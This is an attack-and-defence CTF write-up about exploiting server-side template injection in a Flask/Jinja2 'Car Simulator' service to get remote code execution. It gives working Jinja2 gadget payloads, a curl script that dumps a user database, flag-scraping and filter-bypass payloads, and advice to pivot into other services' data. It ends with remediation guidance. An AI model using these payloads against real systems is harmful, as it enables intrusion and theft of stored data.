# Car Simulator — Server-Side Template Injection → RCE

**Event:** i-Hack Attack & Defence CTF 2026
**Service:** Car Simulator — Python / Flask (Jinja2), port **8500**, 2 flagstores
**Class:** Server-Side Template Injection (SSTI) → Remote Code Execution
**Impact:** Arbitrary command execution on every team's vulnbox. Full box read;
all flags (and anything else on disk) are yours.
**Status:** Exploited (team-share `car-exploit.sh`); RCE confirmed.

---

## 1. Summary

Car Simulator lets a user set a profile **`status`**. The server stores that
string and later renders it **as a Jinja2 template** when a profile page is
viewed. Because the user controls the template source, a payload like
`{{ cycler.__init__.__globals__.os.popen('id').read() }}` executes shell
commands on the server.

This is the strongest bug on the board: SSTI → RCE means you don't need the
flagstore ids at all — just run a command that reads the flags off disk.

---

## 2. The vulnerability

`POST /api/profile` accepts a JSON body with a `status` field. The value is
rendered server-side through Jinja2 (Flask's default engine) **without
escaping or sandboxing** — user input becomes template code. Viewing the
rendered profile (`GET /user/<name>` / the profile page) evaluates it.

Jinja2's sandbox is not in play, so the standard `cycler` gadget reaches Python
builtins and `os`:

```
{{ cycler.__init__.__globals__.os.popen('<command>').read() }}
```

`cycler` is an object exposed in the Jinja environment; `.__init__.__globals__`
walks out to module globals, which include `os`; `os.popen(cmd).read()` runs an
arbitrary shell command and returns its output into the rendered page.

---

## 3. Exploitation (from team-share `car-exploit.sh`)

Two requests: **(1)** write the SSTI payload into your profile status, **(2)**
view the profile to trigger rendering and read the command output back.

```bash
IP=10.80.1.2 ; B="http://$IP:8500"
# session cookie obtained by logging in / registering on Car Simulator:
C="session=<your-carsim-session>"

# 1. inject the SSTI payload into the profile status
curl -s "$B/api/profile" -X POST \
  -H 'Content-Type: application/json' \
  -H "Cookie: $C" \
  --data-raw $'{"status":"{{ cycler.__init__.__globals__.os.popen(\'cat /data/users.db | base64\').read() }}"}'

# 2. view the profile -> the template executes, output is embedded in the HTML
curl -s "$B/user/admin" -H "Cookie: $C" > users.db

# the output is wrapped in page HTML; strip tags, then base64 -d if needed
cat users.db | sed -e 's/<[^>]*>//g' > clean-users.db
head clean-users.db
```

The original exploit exfiltrates `/data/users.db` (base64-encoded to survive
HTML rendering, then tag-stripped). With RCE you can read anything the service
user can — config, the sqlite vault, env, other services' data.

> Auth note: the working request carried a Flask `session=` cookie (plus a
> stray `c2_session` JWT left over from the C2 service in the same browser).
> Car Simulator's own auth is the `session=` cookie — get one by
> registering/logging in on port 8500 before injecting.

---

## 4. Farming the flags

You do **not** need attack-data ids for this service — RCE reads the flags
straight off disk. Swap the command for one that greps the flag format:

```
{{ cycler.__init__.__globals__.os.popen('grep -rhoE "[A-Z0-9]{31}=" /data 2>/dev/null').read() }}
```

Per-team farm flow:

1. Register / log in on `http://<ip>:8500` → keep the `session` cookie.
2. `POST /api/profile` with the grep SSTI payload.
3. `GET` the profile render page.
4. Scrape `[A-Z0-9]{31}=` from the response.

Because Car Simulator has 2 flagstores, confirm the flags actually live under
`/data` (dump the DB first to see where the checker plants them); if they sit in
a sqlite table instead of flat files, point the command at that file, e.g.:

```
os.popen('strings /data/*.db | grep -oE "[A-Z0-9]{31}="').read()
```

Drop the finished exploit into `exploits/carsim.py` (contract: takes the target
IP as argv[1], prints flags to stdout) and the farm runs it against all 29
teams. Unlike the C2 IDOR exploit, this path has **no dependency on the `ihack`
client**, so it keeps farming even when the attack-data feed is down.

---

## 5. Payload notes & troubleshooting

- **Encode command output.** Raw output gets mangled by HTML rendering. Base64
  it (`| base64`) and strip tags with `sed 's/<[^>]*>//g'`, or wrap in a marker
  you can regex out.
- **Quoting.** Inside `--data-raw $'...'`, escape the inner single quotes
  (`\'`). Keep the JSON valid — the `status` value is one string.
- **If `cycler` is filtered**, other gadgets reach the same place:
  `{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}`
  or `{{ ''.__class__.__mro__[1].__subclasses__() }}` to enumerate.
- **Confirm first** with a harmless command (`id`, `hostname`) before exfil.

---

## 6. Remediation (defence)

The root cause is rendering user input **as a template**. Fixes, best first:

1. **Never render user data as template source.** Treat `status` as data, not
   code. If the status is shown via a template, pass it through the context:
   ```python
   return render_template_string("{{ status }}", status=user_status)  # safe
   # NOT:  render_template_string(user_status)                         # RCE
   ```
   i.e. the user string must be a *value* substituted into a fixed template,
   never the template itself.
2. If you truly need user-authored templates, use Jinja2's
   `SandboxedEnvironment` — but prefer option 1.
3. As a stop-gap virtual patch, reject statuses containing `{{`, `{%`, or
   `__` at the `/api/profile` input (and, as defence in depth, strip them before
   render). This is a band-aid — attackers bypass naive filters — so ship the
   real fix (option 1) and `rebuild`.

**Checker safety:** the checker sets and reads back a *normal* status string, so
escaping / context-substituting the value does not break it. Verify a plain
status still round-trips (set "driving fast" → view profile → it shows
literally) after patching.

---

## 7. Why this beats the other services

- **No attack-data dependency** — RCE reads flags directly, so it survives
  `ihack` client outages.
- **Single payload, every box** — identical service across all teams.
- **Pivot potential** — RCE on the box can read *other* services' data and
  secrets too; worth dumping env and the other services' `/data` while you're in.
